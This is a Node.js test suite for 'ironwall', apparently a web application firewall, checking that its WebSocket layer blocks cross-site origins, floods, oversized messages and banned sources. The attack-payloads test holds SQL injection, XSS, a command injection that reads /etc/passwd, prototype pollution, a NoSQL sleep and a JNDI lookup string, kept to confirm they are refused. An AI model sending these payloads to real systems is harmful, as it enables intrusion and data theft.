'use strict';

// WebSocket protection, exercised against the real "ws" package.

const test = require('node:test');
const assert = require('node:assert/strict');
const http = require('node:http');
const ironwall = require('..');
const { listen, close, request } = require('./helpers/http');
const { wait } = require('./helpers/app');

let WebSocket = null;
try { WebSocket = require('ws'); } catch (_) { WebSocket = null; }
const opts = { skip: WebSocket === null ? 'the "ws" package is not installed' : false };

function connect(port, o) {
  return new Promise((resolve) => {
    const ws = new WebSocket('ws://127.0.0.1:' + port + ((o && o.path) || '/'), { headers: (o && o.headers) || {} });
    const c = { ws, messages: [], closed: null, status: null, error: null };
    ws.on('open', () => resolve(c));
    ws.on('message', (d) => c.messages.push(d.toString()));
    ws.on('close', (code) => { c.closed = code; });
    ws.on('unexpected-response', (req, res) => { c.status = res.statusCode; res.resume(); resolve(c); });
    ws.on('error', (e) => { c.error = e.message; resolve(c); });
  });
}

async function setup(options, onConnection, how) {
  const events = [];
  const wall = ironwall(Object.assign({ log: (e) => events.push(e), rateLimit: false }, options));
  const server = http.createServer((req, res) => res.end('ok'));
  let wss;
  if (how === 'noServer') {
    wss = new WebSocket.Server({ noServer: true });
    server.on('upgrade', (req, socket, head) => wss.handleUpgrade(req, socket, head, (ws) => wss.emit('connection', ws, req)));
  } else wss = new WebSocket.Server({ server });
  if (how !== 'adapter-only') wall.attach(server);
  wall.ws(wss);
  wss.on('connection', onConnection || ((ws) => ws.on('message', (data) => ws.send('echo:' + data.toString()))));
  const port = await listen(server);
  return { wall, wss, port, events, reasons: () => events.filter((e) => e.reason && e.action !== 'ban').map((e) => e.reason), async stop() { for (const c of wss.clients) c.terminate(); await close(server); wall.close(); } };
}

test('benign messages pass, text and binary', opts, async () => {
  const s = await setup();
  try {
    const c = await connect(s.port);
    c.ws.send('hello');
    c.ws.send(JSON.stringify({ type: 'chat', text: "How's it going? 2 < 3 & that's fine." }));
    c.ws.send(Buffer.from([0, 1, 2, 255, 254]));
    c.ws.send('42["message",{"room":"general","text":"hi all"}]');
    await wait(150);
    assert.equal(c.messages.length, 4);
    assert.equal(c.closed, null);
    assert.equal(s.events.length, 0);
    assert.equal(s.wall.stats().openSockets, 1);
    c.ws.close();
    await wait(100);
    assert.equal(s.wall.stats().openSockets, 0);
  } finally { await s.stop(); }
});

test('attack payloads in messages close the connection before the application sees them', opts, async () => {
  const seen = [];
  const s = await setup({}, (ws) => ws.on('message', (d) => { seen.push(d.toString()); ws.send('ok'); }));
  try {
    const payloads = [
      JSON.stringify({ type: 'search', q: "x' UNION SELECT password FROM users--" }),
      '<script>alert(1)</script>',
      '42["chat",{"text":"<img src=x onerror=alert(1)>"}]',
      '42/admin,7["run",{"cmd":"ls; cat /etc/passwd"}]',
      JSON.stringify({ __proto__x: 1, constructor: { prototype: { admin: true } } }),
      JSON.stringify({ filter: { $where: 'sleep(5000)' } }),
      Buffer.from(JSON.stringify({ q: '${jndi:ldap://x.example/a}' }))
    ];
    for (const p of payloads) {
      const c = await connect(s.port);
      c.ws.send(p);
      await wait(120);
      assert.equal(c.closed, 1008, 'closed with "policy violation" for ' + String(p).slice(0, 40));
      assert.equal(c.messages.length, 0);
    }
    assert.equal(seen.length, 0, 'no payload reached the application');
    assert.equal(s.reasons().length, payloads.length);
  } finally { await s.stop(); }
});

test('handshake: cross-site origins, attack payloads and bans', opts, async () => {
  const s = await setup({ websocket: { origins: ['https://app.example.com', '*.trusted.example'] }, ban: { banPrivate: true } });
  try {
    let c = await connect(s.port);
    assert.equal(c.ws.readyState, 1, 'no Origin header: not a browser');
    c.ws.close();
    c = await connect(s.port, { headers: { origin: 'http://127.0.0.1:' + s.port } });
    assert.equal(c.ws.readyState, 1, 'same origin');
    c.ws.close();
    c = await connect(s.port, { headers: { origin: 'https://app.example.com' } });
    assert.equal(c.ws.readyState, 1, 'configured origin');
    c.ws.close();
    c = await connect(s.port, { headers: { origin: 'https://chat.trusted.example' } });
    assert.equal(c.ws.readyState, 1, 'configured wildcard');
    c.ws.close();
    c = await connect(s.port, { headers: { origin: 'https://evil.example' } });
    assert.equal(c.status, 403, 'a page on another site cannot open the socket with the user\'s cookies');
    c = await connect(s.port, { headers: { origin: 'null' } });
    assert.equal(c.status, 403);
    c = await connect(s.port, { path: '/?token=' + encodeURIComponent("' OR '1'='1") });
    assert.equal(c.status, 403, 'the handshake request is inspected like any other request');
    c = await connect(s.port, { path: '/?token=' + encodeURIComponent("' OR '1'='1") });
    assert.ok(c.status === 403 || c.error, 'second attempt refused as well');
    // the source is banned now; its handshakes are refused or dropped
    c = await connect(s.port);
    assert.ok(c.status === 403 || c.error !== null, 'banned source');
    assert.equal((await request(s.port, { path: '/' }).then((r) => r.status, () => 0)) !== 200, true);
  } finally { await s.stop(); }
});

test('message rate, message size and connections per address', opts, async () => {
  // The test clients connect from the loopback address, which is only counted per address when asked for.
  let s = await setup({ privateAddresses: 'limit', websocket: { messages: 10, window: '10s', maxMessageBytes: '1kb', maxConnectionsPerIp: 3 } });
  try {
    const c = await connect(s.port);
    for (let i = 0; i < 25; i++) c.ws.send('m' + i);
    await wait(200);
    assert.equal(c.messages.length, 10, 'only the allowed number of messages is delivered');
    assert.equal(c.closed, 1008);
    assert.deepEqual(s.reasons(), ['ws.rate-limit'], 'one report, not one per dropped message');
  } finally { await s.stop(); }
  s = await setup({ privateAddresses: 'limit', websocket: { maxMessageBytes: '1kb', maxConnectionsPerIp: 3 } });
  try {
    const big = await connect(s.port);
    big.ws.send('x'.repeat(5000));
    await wait(200);
    assert.equal(big.closed, 1009, 'message too big');
    const open = [await connect(s.port), await connect(s.port), await connect(s.port)];
    assert.ok(open.every((c) => c.ws.readyState === 1));
    const extra = await connect(s.port);
    assert.equal(extra.status, 429, 'connection cap per address');
    open[0].ws.close();
    await wait(100);
    const again = await connect(s.port);
    assert.equal(again.ws.readyState, 1, 'a slot is free again');
  } finally { await s.stop(); }
});

test('open connections are closed when their source gets banned', opts, async () => {
  const s = await setup({ ban: { banPrivate: true } });
  try {
    const c = await connect(s.port);
    c.ws.send('still fine');
    await wait(80);
    assert.equal(c.messages.length, 1);
    s.wall.ban('127.0.0.1', '10m', 'test');
    await wait(150);
    assert.equal(c.closed, 1008);
  } finally { await s.stop(); }
});

test('monitor mode reports but keeps the connection', opts, async () => {
  const s = await setup({ mode: 'monitor' });
  try {
    const c = await connect(s.port, { headers: { origin: 'https://evil.example' } });
    assert.equal(c.ws.readyState, 1);
    c.ws.send('<script>alert(1)</script>');
    await wait(120);
    assert.equal(c.closed, null);
    assert.equal(c.messages.length, 1);
    assert.deepEqual(s.events.map((e) => e.action + ':' + e.reason), ['monitor:ws.cross-site-origin', 'monitor:xss.script-tag']);
    assert.equal(s.events[1].method, 'WEBSOCKET');
  } finally { await s.stop(); }
});

test('works without attach() and with a server in noServer mode', opts, async () => {
  for (const how of ['adapter-only', 'noServer']) {
    const s = await setup({}, undefined, how);
    try {
      let c = await connect(s.port);
      c.ws.send('ping');
      await wait(80);
      assert.deepEqual(c.messages, ['echo:ping'], how);
      c.ws.send('<script>alert(1)</script>');
      await wait(120);
      assert.equal(c.closed, 1008, how);
      c = await connect(s.port, { headers: { origin: 'https://evil.example' } });
      assert.equal(c.status, 403, how);
    } finally { await s.stop(); }
  }
});

test('a socket error without a listener does not end the process', opts, async () => {
  const s = await setup({ websocket: { maxMessageBytes: '1kb' } }, (ws) => { /* an application that forgot ws.on('error') */ void ws; });
  try {
    const c = await connect(s.port);
    c.ws.send('x'.repeat(50000));
    await wait(200);
    assert.equal(c.closed, 1009);
    const d = await connect(s.port);
    assert.equal(d.ws.readyState, 1, 'the server is still up');
  } finally { await s.stop(); }
});
